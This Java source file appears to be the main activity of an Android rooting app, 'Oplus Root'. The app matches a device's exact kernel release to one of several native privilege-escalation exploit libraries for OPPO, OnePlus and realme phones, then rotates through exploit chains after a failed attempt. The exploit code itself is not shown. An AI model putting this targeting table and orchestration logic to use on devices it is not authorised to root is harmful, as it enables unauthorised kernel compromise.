package com.littlecodesauce.oplusroot;

import android.app.Activity;
import android.app.AlertDialog;
import android.app.Dialog;
import android.app.DownloadManager;
import android.content.BroadcastReceiver;
import android.content.ClipData;
import android.content.ContentValues;
import android.content.ClipboardManager;
import android.content.Context;
import android.content.Intent;
import android.content.IntentFilter;
import android.content.SharedPreferences;
import android.content.pm.PackageInfo;
import android.content.pm.PackageManager;
import android.content.res.AssetManager;
import android.content.res.ColorStateList;
import android.graphics.Canvas;
import android.graphics.Color;
import android.graphics.LinearGradient;
import android.graphics.Paint;
import android.graphics.RectF;
import android.graphics.Shader;
import android.graphics.Typeface;
import android.graphics.drawable.ColorDrawable;
import android.graphics.drawable.Drawable;
import android.graphics.drawable.GradientDrawable;
import android.graphics.drawable.RippleDrawable;
import android.database.Cursor;
import android.net.Uri;
import android.net.VpnService;
import android.os.Build;
import android.os.Bundle;
import android.os.Environment;
import android.os.Handler;
import android.os.Looper;
import android.provider.MediaStore;
import android.provider.Settings;
import android.view.Gravity;
import android.view.MotionEvent;
import android.view.View;
import android.view.Window;
import android.view.WindowManager;
import android.widget.Button;
import android.widget.CheckBox;
import android.widget.CompoundButton;
import android.widget.FrameLayout;
import android.widget.LinearLayout;
import android.widget.ProgressBar;
import android.widget.ScrollView;
import android.widget.TextView;
import android.widget.Toast;

import java.io.BufferedReader;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.io.RandomAccessFile;
import java.net.HttpURLConnection;
import java.net.URL;
import java.util.ArrayList;
import java.util.List;
import java.util.regex.Matcher;
import java.util.regex.Pattern;

import org.json.JSONArray;
import org.json.JSONObject;

/**
 * Polished multi-model Shizuku front-end.  The actual exploit engines are the
 * unmodified Shark-en runners matched by exact uname -r.
 */
public class MainActivity extends Activity {
    private static final int REQ = 1001;
    private static final int REQ_VPN = 1002;
    private static final String[] UPDATE_URLS = {
            /* Ordered by measured reachability, not by preference:
             * raw/ghfast/ghproxy routinely time out here, the two proxies below
             * answer within a few seconds. */
            "https://gh.dpik.top/https://raw.githubusercontent.com/touchscale/Oplus-Multi-Root/main/update.json",
            "https://gh-proxy.com/https://raw.githubusercontent.com/touchscale/Oplus-Multi-Root/main/update.json",
            "https://raw.githubusercontent.com/touchscale/Oplus-Multi-Root/main/update.json",
            "https://ghproxy.net/https://raw.githubusercontent.com/touchscale/Oplus-Multi-Root/main/update.json",
            "https://ghfast.top/https://raw.githubusercontent.com/touchscale/Oplus-Multi-Root/main/update.json"
    };

    /* Lanzou folder share used as the primary APK download source. The file
     * matching update.json's versionName is resolved on demand; the existing
     * GitHub/jsDelivr mirrors stay as fallback. */
    private static final String LANZOU_FOLDER_DEFAULT =
            "https://wwavo.lanzouq.com/b00g4qq8eb";
    private static final String LANZOU_UA =
            "Mozilla/5.0 (Linux; Android 13; Pixel 7) AppleWebKit/537.36 "
            + "(KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36";

    /* name passed to Shark, package name, display label */
    private static final String[][] MANAGERS = {
            {"kernelsu", "me.weishu.kernelsu", "KernelSU"},
            {"next", "com.rifsxd.ksunext", "KernelSU Next"},
            {"bakasu", "com.resukisu.resukisu", "BakaSU"},
            {"sukisu", "com.sukisu.ultra", "SukiSU Ultra"},
            {"yukisu", "org.rouyashiki.yukisu", "YukiSU"},
            {"nova", "com.sukisu.nova", "SukiSU Nova"},
            {"finasu", "me.yuki.fina", "FinaSU"},
            {"milksu", "io.milksu.manager", "MilkSU"},
            {"sevenk", "com.sevenk.core", "7kimisu"}
    };

    /* Colors */
    private static final int BG0 = 0xFF06111C;
    private static final int BG1 = 0xFF0B1C2D;
    private static final int CARD = 0xEE0F2031;
    private static final int CARD_STROKE = 0xFF1E3A52;
    private static final String REPO_URL = "https://github.com/touchscale/Oplus-Multi-Root";
    /* 运行日志文件（/data/local/tmp）；自动快照与导出共用这份清单。 */
    /** 导出日志时批量读取的看门狗超时（毫秒）。 */
    private static final long EXPORT_WAIT_MS = 25000;
    private static final String[] RUN_LOG_FILES = {
            "/data/local/tmp/timer98260.log",
            /* 6.1 两段式收尾的阶段日志（stage 脚本分别重定向）：capfirst / ksu2 */
            "/data/local/tmp/oplus98260_capfirst.log",
            "/data/local/tmp/oplus98260_ksu.log",
            "/data/local/tmp/cve99491_findn5/tool.log",
            "/data/local/tmp/cve99491_findn5/late-load.txt",
            "/data/local/tmp/cve99491/tool.log",
            "/data/local/tmp/cve99491/exp.log",
            "/data/local/tmp/cve99491/exp2.log",
            "/data/local/tmp/shark_ic.log",
            "/data/local/tmp/shark_last.log",
            "/data/local/tmp/ghostlock49.log",
            "/data/local/tmp/ghostlock49_ksu.log",
            "/data/local/tmp/cve143204.log",
            "/data/local/tmp/cve99491_run.log",
            "/data/local/tmp/cve143204_61821.log",
            /* CVE-2026-97935（橘子提权）的引擎阶段日志 */
            "/data/local/tmp/juzi-stage.log",
    };
    private static final String AUTHOR_URL = "https://www.coolapk.com/u/17782616";
    private static final String QQ_GROUP_URL = "https://qun.qq.com/universal-share/share?ac=1&authKey=5zqzvzMIhafGRZCdtEY0BrIq33Cf%2BlLeY%2F6BmEGjITuFpRCdB3niWi2jT9K32QbD&busi_data=eyJncm91cENvZGUiOiI3MTMxMDQwMjYiLCJ0b2tlbiI6InNtd0o0RVQ0MDZBSHhoSldWNjkrVWhYL3dpVkN5Y1dpaVNqOS9qc3k4bDgycllVeEtUZmJrN0M2VEJ4aDZSQ0kiLCJ1aW4iOiI4NjM1MTY5NTgifQ%3D%3D&data=qt1QIrcvr7dyw3wLJ5X0qxQuV_t0LQtFM1WIekHhmM6LIDxucYRoBVAZdKQ44Huj2Lp3Zorh_vYZ4sv62rAJGw&svctype=4&tempid=h5_group_info";
    private static final int TEXT = 0xFFEAF4FF;
    private static final int MUTED = 0xFF8FA9BF;
    private static final int ACCENT = 0xFF5EEAD4;
    private static final int BLUE = 0xFF60A5FA;
    private static final int ACTIVE_MUTED = 0xFF8FA9BF;

    /* release, runner library, runner argument, payload command (optional) */
    private static final String[][] MAP = {
            // OPPO A2x 5G PJS110 Android 14 (4.19.191+) GhostLock 4.19
            {"4.19.191+", "libghostlock49.so", "--load-prebuilt-profile", ""},
            // OPPO Reno PCAM00 Android 11 (4.9.227-perf+) experimental GhostLock
            {"4.9.227-perf+", "libghostlock49.so", "--load-prebuilt-profile", ""},
            // 6.1.157 - OnePlus 12 / Ace5 / 13R family
            {"6.1.157-android14-11-o-g3d5d51510424", "libk61157.so", "ksu", "yes"},
            {"6.1.157-android14-11-o-ge6e1b4945763", "libk61157.so", "ksu", "yes"},
            {"6.1.157-android14-11-o-g7cdd565ce1ed", "libkace5.so", "ksu", "yes"},
            {"6.1.157-android14-11-o-gaf313efe1149", "libkace5.so", "ksu", "yes"},
            // OnePlus Turbo 6V 17.0.0.101 (6.1.157 g5f64f501685f, identical layout to OnePlus 12)
            {"6.1.157-android14-11-o-g5f64f501685f", "libk61157.so", "ksu", "yes"},
            // OnePlus 12 CPH2581 17.0.2.300 (6.1.157 g9cea0a157758)
            {"6.1.157-android14-11-o-g9cea0a157758", "libk61157.so", "ksu", "yes"},
            // OnePlus 12 EU/Global 17.0.2.300 (6.1.157 g8d67660c4543)
            {"6.1.157-android14-11-o-g8d67660c4543", "libk61157.so", "ksu", "yes"},
            // OPPO Find X7 Ultra / 卫星通信版 17.0.2.300 (6.1.157 g7aec5f0fcc25)
            {"6.1.157-android14-11-o-g7aec5f0fcc25", "libk61157.so", "ksu", "yes"},
            // OnePlus Ace 3 Pro / Ace 3V ColorOS 17.0.1.200 (98260 Timer only)
            {"6.1.157-android14-11-o-gfa18a61ca1b1", "libtimer98260.so", "timer", ""},
            // OnePlus Ace 3 Pro 16.0.5.1001 (6.1.141 gffc54a6d2287)
            {"6.1.141-android14-11-o-gffc54a6d2287", "libtimer98260.so", "timer", ""},
            // OPPO A5 Pro 5G (PKP110) 16.0.5.1301 (6.1.157 g51751622ada0)
            {"6.1.157-android14-11-o-g51751622ada0", "libtimer98260.so", "timer", ""},
            // OPPO Pad 3 (OPD2405) 16.0.5.1301
            {"6.1.157-android14-11-o-g80a775ace889", "libtimer98260.so", "timer", ""},
            // OnePlus 12 India (CPH2573) 16.0.2.400(EX01) (6.1.118 gfc5804d837ba)
            {"6.1.118-android14-11-o-gfc5804d837ba", "libtimer98260.so", "timer", ""},
            // OnePlus Pad Pro (OPD2404) 14.1.0.602(CN01) (6.1.75 gdbbbe9ebaaa8)
            {"6.1.75-android14-11-o-gdbbbe9ebaaa8", "libtimer98260.so", "timer", ""},
            // OPPO Reno13 / Reno13 Pro ColorOS 17.0.1.210 (6.1.172 gf87ad508a2ff)
            {"6.1.172-android14-11-o-gf87ad508a2ff", "libtimer98260.so", "timer", ""},
            // OPPO Find X7 17.0.2.301 (6.1.172 gda8dce8b8555)
            {"6.1.172-android14-11-o-gda8dce8b8555", "libtimer98260.so", "timer", ""},
            // OPPO Reno14 (PLA110) 17.0.1.200 (6.1.172 gf0e9dec45b4f)
            {"6.1.172-android14-11-o-gf0e9dec45b4f", "libtimer98260.so", "timer", ""},
            // OnePlus Turbo 6X (PYS110) 16.0.5.1308 (6.1.157 g9f3e0d04f8d6)
            {"6.1.157-android14-11-o-g9f3e0d04f8d6", "libtimer98260.so", "timer", ""},
            // realme Neo7 17.0.0.105 (6.1.157 g7335883bfebb)
            {"6.1.157-android14-11-o-g7335883bfebb", "libtimer98260.so", "timer", ""},
            // OnePlus Ace 5 (PKG110) ColorOS 17.0.1.200
            {"6.1.157-android14-11-o-gdc612721d560", "libtimer98260.so", "timer", ""},
            // OnePlus Ace 5 竞速版 16.0.5.701
            {"6.1.134-android14-11-o-ge00e8c16c614", "libtimer98260.so", "timer", ""},
            {"6.1.57-android14-11-o-gc85bab029513", "libtimer98260.so", "timer", ""},
            // realme GT5 Pro ColorOS 17.0.0.120 (98260 Timer only)
            {"6.1.157-android14-11-o-gdb34703cc893", "libtimer98260.so", "timer", ""},
            // OnePlus Ace5 Race 17.0.x.101 (6.1.157 ga05da223fb30)
            {"6.1.157-android14-11-o-ga05da223fb30", "libtimer98260.so", "timer", ""},
            // OnePlus Ace 5 竞速版 16.0.10.501 (6.1.157 gc2dad16af736)
            {"6.1.157-android14-11-o-gc2dad16af736", "libtimer98260.so", "timer", ""},
            // vivo Y500 6.1.145 (g02f12e7bde97)
            {"6.1.145-android14-11-g02f12e7bde97", "libtimer98260.so", "timer", ""},
            {"6.1.157-android14-11-o-gb97151f644be", "libtimer98260.so", "timer", ""},
            // OPPO Find X8s+ PLB110 15.0.1.605 / OnePlus 13 15.0.0.851 (6.6.66 g4dc61d72e02f)
            {"6.6.66-android15-8-g4dc61d72e02f-abogki415959920-4k", "libtimer98260.so", "timer", ""},
            // realme 10 Pro+ (RMX3687) 15.0.0.1630 (6.6.82 g3b30dff93dd7)
            {"6.6.82-android15-8-o-g3b30dff93dd7-4k", "libtimer98260.so", "timer", ""},
            // 6.6.118 - OnePlus 13 / Ace6 / Find X8 Ultra / Realme GT8 / K13 ...
            {"6.6.118-android15-8-gc4127a25dcf3-ab15863337-4k", "libk66118.so", "run", ""},
            {"6.6.118-android15-8-gb1422e39c313-abogki552867473-4k", "libk66118.so", "run", ""},
            {"6.6.118-android15-8-g9bc34d5b0c79-abogki537459655-4k", "libk66118.so", "run", ""},
            // OnePlus 13T ColorOS 17.0.2.300
            {"6.6.118-android15-8-ge10635625ae9-abogki577807702-4k", "libk66118_13t.so", "run", ""},
            // OnePlus 13 / OnePlus Ace 6 16.0.10.500–501 (6.6.118 g93e223c276e7)
            {"6.6.118-android15-8-g93e223c276e7-abogki500782043-4k", "libk66118.so", "run", ""},
            // realme GT7 Pro 15.0.0.510 (6.6.30 g013ec21bba94)
            {"6.6.30-android15-8-g013ec21bba94-abogki383916444-4k", "libk66118.so", "run", ""},
            // OPPO Find X8 (PKB110) 15.0.0.832 (6.6.30 g03734e3049cb)
            {"6.6.30-android15-8-g03734e3049cb-ab12479134-4k", "libk66118.so", "run", ""},
            // OPPO Find X8 (PKB110) 15.0.0.204 (6.6.30 gc6f5283046c6)
            {"6.6.30-android15-8-gc6f5283046c6-ab12364222-4k", "libk66118.so", "run", ""},
            {"6.6.118-android15-8-gec30016c2cfd-abogki573470180-4k", "libk66118.so", "run", ""},
            // 6.12.38 - Ace6T / Realme Neo8
            {"6.12.38-android16-5-g844001fb8721-ab14552068-4k", "libk61238.so", "run", ""},
            // 6.12.58 - OnePlus 15 / Pad3 Pro / Find X9 JP / Pad Mini / Ace6 Ultimate 16.0.10.500
            {"6.12.58-android16-6-g925a103d123c-ab15898589-4k", "libk61258.so", "run", ""},
            {"6.12.58-android16-6-g7704a1ae279b-ab15213644-4k", "libk61258.so", "run", ""},
            // OPPO Reno12 16.0.5.1300 (6.12.58 g96c5b8ea00fb)
            {"6.12.58-android16-6-o-g96c5b8ea00fb-4k", "libtimer98260.so", "timer", ""},
            // 6.12.69 - OnePlus 15/15T/Ace6T/Ace6 Ultra/Ace7, Find X9 series, RMX5200 ...
            {"6.6.118-android15-8-gcfe96e1b603c-ab16683816-4k", "libk66118.so", "run", ""},
            {"6.12.69-android16-6-g242e1a07f878-ab15865446-4k", "libk61269.so", "run", ""},
            {"6.12.69-android16-6-g5fd39602326e-ab16372235-4k", "libk61269.so", "run", ""},
            // OPPO K13 Turbo 16.0.3.501 (6.6.89 ge6068c2aa11d)
            {"6.6.89-android15-8-ge6068c2aa11d-abogki454747580-4k", "libk66118.so", "run", ""},
            // OnePlus 13T 16.0.3.501 (6.6.89 gf4dc45704e54)
            {"6.6.89-android15-8-gf4dc45704e54-abogki446052083-4k", "libk66118.so", "run", ""},
            // OnePlus 13T 16.0.5.701 / 7.200 / 8.300 (6.6.89 g7e1f3c083cc6)
            {"6.6.89-android15-8-g7e1f3c083cc6-abogki467167594-4k", "libk66118.so", "run", ""},
            // OPPO Find X8 / X8 Pro 17.0.2.300/301 (6.6.118 g443a198f58bf)
            {"6.6.118-android15-8-g443a198f58bf-ab16467009-4k", "libk66118.so", "run", ""},
            // OPPO Find X6 Pro / OnePlus 11 17.0.1.200 (5.15.197 g5db9a745ae6b)
            {"5.15.197-android13-8-o-01222-g5db9a745ae6b", "libk66118.so", "run", ""},
            // OPPO Find X6 17.0.1.200 (5.15.197 ge6333e77a9d9)
            {"5.15.197-android13-8-o-ge6333e77a9d9", "libk66118.so", "run", ""},
            {"5.15.197-android13-8-o-01215-gebb3f44fc108", "libtimer98260.so", "timer", ""},
            // realme GT5 150W 16.0.5.1300
            {"5.15.197-android13-8-o-01214-gbee5b6ef6244", "libtimer98260.so", "timer", ""},
            // OPPO K13s 5G (PLL110) 16.0.5.1301 (5.15.197 g85a48af44353)
            {"5.15.197-android13-8-o-01328-g85a48af44353", "libtimer98260.so", "timer", ""},
            // 新增（boot.img 生成 profile）
            {"6.6.118-android15-8-g0908354dac1b-ab16143355-4k", "libtimer98260.so", "timer", ""},
            {"5.15.197-android13-8-o-g00d4e8e246c3", "libtimer98260.so", "timer", ""},
            {"6.12.69-android16-6-gb1d12d482d76-ab16966461-4k", "libcph2841.so", "run", ""},
            // realme GT8 Pro 16.0.10.501 (6.12.23 gb2a876903b49)
            {"6.12.23-android16-5-gb2a876903b49-ab14541642-4k", "libk61238.so", "run", ""},
            // OnePlus 15 16.0.5.701 (6.12.23 g188c695beb6d)
            {"6.12.23-android16-5-g188c695beb6d-ab14367805-4k", "libk61238.so", "run", ""},
            // 6.18.21 - OnePlus 16 / Find X10 Pro Max
            {"6.18.21-android17-5-gf957accaf563-ab15926176-4k", "libk61821.so", "run", ""},
            {"6.18.21-android17-5-g7fcbffcad3e1-ab16353812-4k", "libk61821.so", "run", ""},
            {"6.18.21-android17-5-g5489049a8442-ab16881216-4k", "libk61821r.so", "--mode=real_cred", ""},
            {"6.18.21-android17-5-o-g2e4dc058def9-4k", "libk99491real.so", "--mode=real_cred", ""},
            {"6.18.21-android17-5-o-g22682f37bda8-4k", "libk99491real.so", "--mode=real_cred", ""},
            // realme V70 17.0.1.100
            {"6.18.21-android17-5-o-gc3fe2bc1b709-4k", "libtimer98260.so", "timer", ""},
            // OPPO A96 5G (PFUM10) 5.4.254 g977b99b1fbb9 - CVE-2026-143204 experimental
            {"5.4.254-qgki-g977b99b1fbb9", "uar_pfum10", "profile_pfum10_54254_cve143204.json", ""},
    };

    private final Handler ui = new Handler(Looper.getMainLooper());
    private final StringBuilder log = new StringBuilder();

    private TextView logView, kernelText, engineText;
    private ScrollView logScroll;
    private View homePage, aboutPage, disclaimerPage, usagePage;
    private FrameLayout pageHost;
    private LinearLayout tabHome, tabSettings, tabAbout, tabBar;
    private ProgressBar busy;
    private TextView statusChip, shizukuChip, managerChip;
    private Button runBtn, checkBtn, permBtn;
    private boolean running;

    private String release = "?";
    private String[] match;
    private List<Option> options = new ArrayList<Option>();
    private int selectedOption = 0;
    private LinearLayout exploitRow;
    private TextView exploitHint;
    private TextView deviceText;
    private CheckBox sameBoot;
    private CheckBox allowShell;
    private CheckBox autoDisableDevopts;
    private TextView updateBtn;
    private TextView managerSelector;
    private boolean updating;
    private boolean updateChecking;
    private boolean permissionPolling;
    private boolean logAutoScroll = true;
    private SharedPreferences prefs;
    private boolean managerManual;
    private int managerIndex;
    private String managerName = "kernelsu";
    private String managerPkg = "me.weishu.kernelsu";
    private String managerLabel = "KernelSU";

    private final rikka.shizuku.Shizuku.OnRequestPermissionResultListener permListener =
            new rikka.shizuku.Shizuku.OnRequestPermissionResultListener() {
                @Override public void onRequestPermissionResult(int requestCode, int grantResult) {
                    append("授权结果: " + requestCode + " -> " + grantResult);
                    if (grantResult == PackageManager.PERMISSION_GRANTED) {
                        Shz.setPermissionGranted(true);
                        append("[+] " + Shz.channelName() + " 授权已通过，正在刷新状态。");
                    }
                    refreshShizuku(false);
                }
            };

    /* Shizuku 服务启动 / 挂掉时自动刷新状态，不用手动点「检查状态」。 */
    private final rikka.shizuku.Shizuku.OnBinderReceivedListener binderReceivedListener =
            new rikka.shizuku.Shizuku.OnBinderReceivedListener() {
                @Override public void onBinderReceived() {
                    ui.postDelayed(new Runnable() {
                        @Override public void run() {
                            /* MonetSU 也会往 .shizuku 端点投 binder；等它自己的
                             * .monetsu 端点到了再判通道，避免重复日志。 */
                            if (!Shz.monetPing())
                                append("[+] Shizuku 服务已连接，自动刷新状态。");
                            refreshShizuku(false);
                        }
                    }, 1200);
                }
            };

    private final com.monetcarlos.monetsu.MonetSU.OnRequestPermissionResultListener monetPermListener =
            new com.monetcarlos.monetsu.MonetSU.OnRequestPermissionResultListener() {
                @Override public void onRequestPermissionResult(int requestCode, int grantResult) {
                    append("授权结果(MonetSU): " + requestCode + " -> " + grantResult);
                    if (grantResult == PackageManager.PERMISSION_GRANTED) {
                        Shz.setPermissionGranted(true);
                        append("[+] MonetSU 授权已通过，正在刷新状态。");
                    }
                    refreshShizuku(false);
                }
            };

    private final com.monetcarlos.monetsu.MonetSU.OnBinderReceivedListener monetBinderListener =
            new com.monetcarlos.monetsu.MonetSU.OnBinderReceivedListener() {
                @Override public void onBinderReceived() {
                    ui.post(new Runnable() {
                        @Override public void run() {
                            append("[+] MonetSU 服务已连接，自动刷新状态。");
                            refreshShizuku(false);
                        }
                    });
                }
            };

    private final com.monetcarlos.monetsu.MonetSU.OnBinderDeadListener monetDeadListener =
            new com.monetcarlos.monetsu.MonetSU.OnBinderDeadListener() {
                @Override public void onBinderDead() {
                    ui.post(new Runnable() {
                        @Override public void run() { refreshShizuku(false); }
                    });
                }
            };

    private final rikka.shizuku.Shizuku.OnBinderDeadListener binderDeadListener =
            new rikka.shizuku.Shizuku.OnBinderDeadListener() {
                @Override public void onBinderDead() {
                    ui.post(new Runnable() {
                        @Override public void run() {
                            refreshShizuku(false);
                        }
                    });
                }
            };

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        styleWindow();
        release = readRelease();
        match = findRelease(release);
        options = buildOptions(match);
        prefs = getSharedPreferences("oplus_root", MODE_PRIVATE);
        WirelessAdb.init(this);
        cleanupOldUpdateApks(this, false);
        scheduleUpdateCleanup(this);
        try {
            registerReceiver(wadbStateReceiver, new IntentFilter(
                    WirelessDebugService.ACTION_STATE), Context.RECEIVER_NOT_EXPORTED);
        } catch (Throwable ignored) {}
        kpSelected = prefs.getString("kp_selected", "");
        if (kpSelected != null && kpSelected.length() == 0) kpSelected = null;
        applySelectedKernel(false);

        managerManual = prefs.getBoolean("manager_manual", false);
        managerIndex = prefs.getInt("manager_index", 0);
        if (managerIndex < 0 || managerIndex >= MANAGERS.length) managerIndex = 0;
        applyManager(managerIndex);

        selectedOption = 0;
        for (int i = 0; i < options.size(); i++) {
            if (options.get(i).available) { selectedOption = i; break; }
        }

        boolean switched = false;
        String lastBoot = prefs.getString("last_boot", "");
        String lastResult = prefs.getString("last_result", "");
        String lastId = prefs.getString("last_exploit", "");
        String nowBoot = readBootId();
        boolean keepCphOnPmb110 = lastId.equals("cve99491-gb1d")
                && (Build.MODEL.contains("PMB110") || Build.MODEL.contains("OP64D7L1"));
        if (!nowBoot.isEmpty() && !nowBoot.equals(lastBoot)
                && ("fail".equals(lastResult) || "started".equals(lastResult))
                && options.size() > 1 && !keepCphOnPmb110) {
            /* 轮转：记住这次“全试一遍”周期里试过的选项，优先选没试过的；
             * 只有全试过了才归零重来。旧的“第一个 != 上次”会在两条链之间
             * 来回（99491 <-> 143204），剩下的那条永远轮不到。 */
            java.util.List<String> tried = new java.util.ArrayList<String>();
            String triedRaw = prefs.getString("tried_ids", "");

            for (String t : triedRaw.split(","))
                if (t.length() > 0) tried.add(t);
            if (lastId != null && lastId.length() > 0 && !tried.contains(lastId))
                tried.add(lastId);
            int pick = -1;

            for (int i = 0; i < options.size(); i++) {
                if (options.get(i).available && !tried.contains(options.get(i).id)) {
                    pick = i;
                    break;
                }
            }
            if (pick < 0) {
                tried.clear();          /* 全试过一遍 → 从头再来 */
                tried.add(lastId);
                for (int i = 0; i < options.size(); i++) {
                    if (options.get(i).available && !options.get(i).id.equals(lastId)) {
                        pick = i;
                        break;
                    }
                }
            }
            if (pick >= 0) {
                selectedOption = pick;
                tried.add(options.get(pick).id);
                switched = true;
            }
            StringBuilder tb = new StringBuilder();

            for (int i = 0; i < tried.size(); i++) {
                if (i > 0) tb.append(',');
                tb.append(tried.get(i));
            }
            prefs.edit().putString("tried_ids", tb.toString()).apply();
        }
        homePage = buildUi();
        applySelectedKernel(true);
        setContentView(buildRoot());

        try {
            rikka.shizuku.Shizuku.addRequestPermissionResultListener(permListener);
        } catch (Throwable ignored) {}
        try {
            rikka.shizuku.Shizuku.addBinderReceivedListenerSticky(binderReceivedListener);
            rikka.shizuku.Shizuku.addBinderDeadListener(binderDeadListener);
        } catch (Throwable ignored) {}
        try {
            com.monetcarlos.monetsu.MonetSU.addRequestPermissionResultListener(monetPermListener);
            com.monetcarlos.monetsu.MonetSU.addBinderReceivedListenerSticky(monetBinderListener);
            com.monetcarlos.monetsu.MonetSU.addBinderDeadListener(monetDeadListener);
        } catch (Throwable ignored) {}

        restoreLog();
        try {
            PackageInfo startupPi = getPackageManager()
                    .getPackageInfo(getPackageName(), 0);
            append("[app] " + startupPi.versionName + " (" + startupPi.versionCode + ")");
        } catch (Throwable ignored) {}
        append("[os] Android " + Build.VERSION.RELEASE + " (sdk " + Build.VERSION.SDK_INT
                + ") / " + sysProp("ro.build.version.oplusrom", "unknown")
                + " / " + Build.DISPLAY + " / " + deviceName());
        append("等待操作。");
        if (switched) {
            append("上次漏洞 " + lastId + " 未成功或导致重启；检测到新开机，已默认切换到 "
                    + options.get(selectedOption).title + "。");
        } else if (!nowBoot.isEmpty() && nowBoot.equals(lastBoot)
                && ("fail".equals(lastResult) || "started".equals(lastResult))) {
            append("[!] 本次开机已经尝试过提权。请先重启手机；同一开机重复执行会显著增加黄屏/panic 风险。");
        }
        refreshShizuku(false);
        autoReconnectWadb(true);
        checkForUpdates(true);
    }

    @Override
    protected void onResume() {
        super.onResume();
        cleanupOldUpdateApks(this, false);
        if (shizukuChip != null && !running) refreshShizuku(false);
        if (!running) autoReconnectWadb(false);
    }

    @Override
    protected void onDestroy() {
        try {
            rikka.shizuku.Shizuku.removeRequestPermissionResultListener(permListener);
        } catch (Throwable ignored) {}
        try {
            rikka.shizuku.Shizuku.removeBinderReceivedListener(binderReceivedListener);
            rikka.shizuku.Shizuku.removeBinderDeadListener(binderDeadListener);
        } catch (Throwable ignored) {}
        try {
            com.monetcarlos.monetsu.MonetSU.removeRequestPermissionResultListener(monetPermListener);
            com.monetcarlos.monetsu.MonetSU.removeBinderReceivedListener(monetBinderListener);
            com.monetcarlos.monetsu.MonetSU.removeBinderDeadListener(monetDeadListener);
        } catch (Throwable ignored) {}
        try { unregisterReceiver(wadbStateReceiver); } catch (Throwable ignored) {}
        super.onDestroy();
    }

    private final BroadcastReceiver wadbStateReceiver = new BroadcastReceiver() {
        @Override public void onReceive(Context context, Intent intent) {
            append("[+] 无线 ADB 已连接，状态已更新。");
            refreshShizuku(false);
        }
    };

    private void styleWindow() {
        Window w = getWindow();
        w.setStatusBarColor(BG0);
        w.setNavigationBarColor(BG0);
        if (Build.VERSION.SDK_INT >= 29) {
            w.setStatusBarContrastEnforced(false);
            w.setNavigationBarContrastEnforced(false);
        }
        w.getDecorView().setSystemUiVisibility(0);
    }

    private int dp(int v) {
        return (int) (v * getResources().getDisplayMetrics().density + 0.5f);
    }

    private int sp(float v) {
        return (int) (v * getResources().getDisplayMetrics().scaledDensity + 0.5f);
    }

    private GradientDrawable rounded(int fill, float radiusDp) {
        GradientDrawable d = new GradientDrawable();
        d.setColor(fill);
        d.setCornerRadius(dp((int) radiusDp));
        return d;
    }

    private GradientDrawable roundedStroke(int fill, float radiusDp, int stroke) {
        GradientDrawable d = rounded(fill, radiusDp);
        d.setStroke(dp(1), stroke);
        return d;
    }

    private GradientDrawable gradient(float radiusDp, int c1, int c2) {
        GradientDrawable d = new GradientDrawable(
                GradientDrawable.Orientation.TL_BR, new int[]{c1, c2});
        d.setCornerRadius(dp((int) radiusDp));
        return d;
    }

    private Drawable ripple(Drawable content, int color) {
        return new RippleDrawable(ColorStateList.valueOf(color), content, null);
    }

    /** Status bar / navigation bar heights, so content never sits under them. */
    private int[] systemBars() {
        int[] out = new int[2];
        android.util.DisplayMetrics dm = getResources().getDisplayMetrics();
        try {
            if (Build.VERSION.SDK_INT >= 30) {
                android.view.WindowInsets ins = getWindow().getDecorView().getRootWindowInsets();
                if (ins != null) {
                    android.graphics.Insets bars = ins.getInsets(
                            android.view.WindowInsets.Type.systemBars());
                    out[0] = bars.top;
                    out[1] = bars.bottom;
                }
            }
        } catch (Throwable ignored) {}
        if (out[0] == 0) {
            int id = getResources().getIdentifier("status_bar_height", "dimen", "android");
            if (id > 0) out[0] = getResources().getDimensionPixelSize(id);
        }
        if (out[1] == 0) {
            int id = getResources().getIdentifier("navigation_bar_height", "dimen", "android");
            if (id > 0) out[1] = getResources().getDimensionPixelSize(id);
        }
        if (out[0] == 0) out[0] = (int) (24 * dm.density);
        return out;
    }

    private TextView label(String text, float sizeSp, int color) {
        TextView t = new TextView(this);
        t.setText(text);
        t.setTextSize(sizeSp);
        t.setTextColor(color);
        t.setIncludeFontPadding(false);
        return t;
    }

    private View buildUi() {
        ScrollView root = new ScrollView(this);
        root.setFillViewport(true);
        root.setBackground(new GradientDrawable(
                GradientDrawable.Orientation.TL_BR,
                new int[]{BG0, BG1, 0xFF081521}));
        root.setOverScrollMode(View.OVER_SCROLL_NEVER);

        LinearLayout content = new LinearLayout(this);
        content.setOrientation(LinearLayout.VERTICAL);
        content.setPadding(dp(18), dp(20) + systemBars()[0], dp(18),
                dp(104) + systemBars()[1]);
        root.addView(content, new ScrollView.LayoutParams(
                ScrollView.LayoutParams.MATCH_PARENT, ScrollView.LayoutParams.WRAP_CONTENT));

        /* ---------- header ---------- */
        LinearLayout header = new LinearLayout(this);
        header.setOrientation(LinearLayout.HORIZONTAL);
        header.setGravity(Gravity.CENTER_VERTICAL);
        BadgeView badge = new BadgeView(this);
        header.addView(badge, new LinearLayout.LayoutParams(dp(54), dp(54)));

        LinearLayout titleBox = new LinearLayout(this);
        titleBox.setOrientation(LinearLayout.VERTICAL);
        LinearLayout.LayoutParams tlp = new LinearLayout.LayoutParams(0,
                LinearLayout.LayoutParams.WRAP_CONTENT, 1f);
        tlp.leftMargin = dp(14);
        titleBox.setLayoutParams(tlp);
        TextView title = label("Oplus Root", 24f, TEXT);
        title.setTypeface(Typeface.create("sans-serif", Typeface.BOLD));
        titleBox.addView(title);
        TextView sub = label("CVE-2026-98260 / 99491  ·  KernelSU / 分支管理器", 11.5f, MUTED);
        sub.setLetterSpacing(0.04f);
        LinearLayout.LayoutParams slp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.WRAP_CONTENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        slp.topMargin = dp(4);
        titleBox.addView(sub, slp);
        header.addView(titleBox);

        updateBtn = label("检查更新", 10.5f, ACCENT);
        updateBtn.setGravity(Gravity.CENTER);
        updateBtn.setPadding(dp(10), dp(7), dp(10), dp(7));
        updateBtn.setBackground(roundedStroke(0xFF123347, 100, 0xFF1E5A6B));
        updateBtn.setOnClickListener(new View.OnClickListener() {
            @Override public void onClick(View v) { checkForUpdates(false); }
        });
        LinearLayout.LayoutParams ublp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.WRAP_CONTENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        ublp.leftMargin = dp(8);
        header.addView(updateBtn, ublp);
        content.addView(header);

